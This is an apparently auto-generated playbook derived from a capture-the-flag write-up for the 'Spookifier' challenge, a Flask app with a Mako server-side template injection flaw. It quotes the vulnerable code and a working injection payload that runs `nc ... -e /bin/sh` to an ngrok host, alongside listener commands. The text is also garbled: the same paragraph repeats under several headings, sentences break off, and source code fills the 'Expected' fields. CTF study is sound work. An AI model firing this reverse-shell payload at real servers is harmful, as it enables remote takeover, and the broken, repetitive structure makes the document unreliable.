# Spookifier

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-03CE6F4E647A2DEE`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBoo/Web/Spookifier/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Web/Spookifier/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

There's a new trend of an application that generates a spooky name for you. Users of that application later discovered that their real names were also magically changed, causing havoc in their life. Could you help bring down this application? Difficulty: Easy Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance and download a file:

## Concept

There's a new trend of an application that generates a spooky name for you. Users of that application later discovered that their real names were also magically changed, causing havoc in their life. Could you help bring down this application? Difficulty: Easy Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance and download a file:

## Objective

Reproduce the documented solution for Spookifier and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)

## Tools

netcat, python, file, docker

## Phases

### analysis: Background

There's a new trend of an application that generates a spooky name for you. Users of that application later discovered that their real names were also magically changed, causing havoc in their life. Could you help bring down this application? Difficulty: Easy Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance and download a file:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Web/Spookifier]
└─# unzip web_spookifier.zip           
Archive:  web_spookifier.zip
   creating: web_spookifier/
   creating: web_spookifier/challenge/
  inflating: web_spookifier/challenge/run.py  
   creating: web_spookifier/challenge/application/
   creating: web_spookifier/challenge/application/static/
   creating: web_spookifier/challenge/application/static/images/
  inflating: web_spookifier/challenge/application/static/images/vamp.png  
   creating: web_spookifier/challenge/application/static/css/
  inflating: web_spookifier/challenge/application/static/css/index.css  
  inflating: web_spookifier/challenge/application/static/css/nes.css  
   creating: web_spookifier/challenge/application/blueprints/
  inflating: web_spookifier/challenge/application/blueprints/routes.py  
  inflating: web_spookifier/challenge/application/util.py  
   creating: web_spookifier/challenge/application/templates/
  inflating: web_spookifier/challenge/application/templates/index.html  
  inflating: web_spookifier/challenge/application/main.py  
   creating: web_spookifier/con

### flag_recovery: Find the flag

In the routes.py, we can see a route in /: Let's break it down! It has a GET parameter called text coverted = spookify() function in util.py Render a index.html template, and output the converted value If no text GET parameter given, then render index.html Hmm... Rendering a template, maybe it's vulnerable to SSTI (Server-Side Template Injection)? Since the coverted variable is using a function from util.py, let's look at that! In this python script, if we supply text GET parameter in /, it'll r

```py
from flask import Blueprint, request
from flask_mako import render_template
from application.util import spookify

web = Blueprint('web', __name__)

@web.route('/')
def index():
    text = request.args.get('text')
    if(text):
        converted = spookify(text)
        return render_template('index.html',output=converted)
    
    return render_template('index.html',output='')
```

**Expected:** from mako.template import Template

"""
Bunch of sniped fonts are defined in here.
"""

def generate_render(converted_fonts):
	result = '''
		
			{0}
        
        
		
        	{1}
        
        
		
        	{2}
        
        
		
        	{3}
        

	'''.format(*converted_fonts)
	
	return Template(result).render()

def change_font(text_list):
	text_list = [*text_list]
	current_font = []
	all_fonts = []
	
	add_font_to_list = lambda text,font_type : (
		[current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear()
		) and None

	add_font_to_list(text_list, 'font1')
	add_font_to_list(text_list, 'font2')
	add_font_to_list(text_list, 'font3')
	add_font_to_list(text_list, 'font4')

	return all_fonts

def spookify(text):
	converted_fonts = change_font(text_list=text)

	return generate_render(converted_fonts=converted_fonts)
...
┌──(root🌸siunam)-[~/…/Spookifier/web_spookifier/challenge/application]
└─# nc -lnvp 9001
listening on [any] 9001 ...
...
┌──(root🌸siunam)-[~/…/Spookifier/web_spookifier/challenge/application]
└─# ngrok tcp 9001
[

### flag_recovery: Find the flag (command 2)

In the routes.py, we can see a route in /: Let's break it down! It has a GET parameter called text coverted = spookify() function in util.py Render a index.html template, and output the converted value If no text GET parameter given, then render index.html Hmm... Rendering a template, maybe it's vulnerable to SSTI (Server-Side Template Injection)? Since the coverted variable is using a function from util.py, let's look at that! In this python script, if we supply text GET parameter in /, it'll r

```py
${x}
```

**Expected:** from mako.template import Template

"""
Bunch of sniped fonts are defined in here.
"""

def generate_render(converted_fonts):
	result = '''
		
			{0}
        
        
		
        	{1}
        
        
		
        	{2}
        
        
		
        	{3}
        

	'''.format(*converted_fonts)
	
	return Template(result).render()

def change_font(text_list):
	text_list = [*text_list]
	current_font = []
	all_fonts = []
	
	add_font_to_list = lambda text,font_type : (
		[current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear()
		) and None

	add_font_to_list(text_list, 'font1')
	add_font_to_list(text_list, 'font2')
	add_font_to_list(text_list, 'font3')
	add_font_to_list(text_list, 'font4')

	return all_fonts

def spookify(text):
	converted_fonts = change_font(text_list=text)

	return generate_render(converted_fonts=converted_fonts)
...
┌──(root🌸siunam)-[~/…/Spookifier/web_spookifier/challenge/application]
└─# nc -lnvp 9001
listening on [any] 9001 ...
...
┌──(root🌸siunam)-[~/…/Spookifier/web_spookifier/challenge/application]
└─# ngrok tcp 9001
[

### flag_recovery: Find the flag (command 3)

In the routes.py, we can see a route in /: Let's break it down! It has a GET parameter called text coverted = spookify() function in util.py Render a index.html template, and output the converted value If no text GET parameter given, then render index.html Hmm... Rendering a template, maybe it's vulnerable to SSTI (Server-Side Template Injection)? Since the coverted variable is using a function from util.py, let's look at that! In this python script, if we supply text GET parameter in /, it'll r

```py
${self.module.cache.util.os.system("nc 0.tcp.ap.ngrok.io 15113 -e /bin/sh")}
```

**Expected:** from mako.template import Template

"""
Bunch of sniped fonts are defined in here.
"""

def generate_render(converted_fonts):
	result = '''
		
			{0}
        
        
		
        	{1}
        
        
		
        	{2}
        
        
		
        	{3}
        

	'''.format(*converted_fonts)
	
	return Template(result).render()

def change_font(text_list):
	text_list = [*text_list]
	current_font = []
	all_fonts = []
	
	add_font_to_list = lambda text,font_type : (
		[current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear()
		) and None

	add_font_to_list(text_list, 'font1')
	add_font_to_list(text_list, 'font2')
	add_font_to_list(text_list, 'font3')
	add_font_to_list(text_list, 'font4')

	return all_fonts

def spookify(text):
	converted_fonts = change_font(text_list=text)

	return generate_render(converted_fonts=converted_fonts)
...
┌──(root🌸siunam)-[~/…/Spookifier/web_spookifier/challenge/application]
└─# nc -lnvp 9001
listening on [any] 9001 ...
...
┌──(root🌸siunam)-[~/…/Spookifier/web_spookifier/challenge/application]
└─# ngrok tcp 9001
[

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBoo/Web/Spookifier/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Web/Spookifier/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
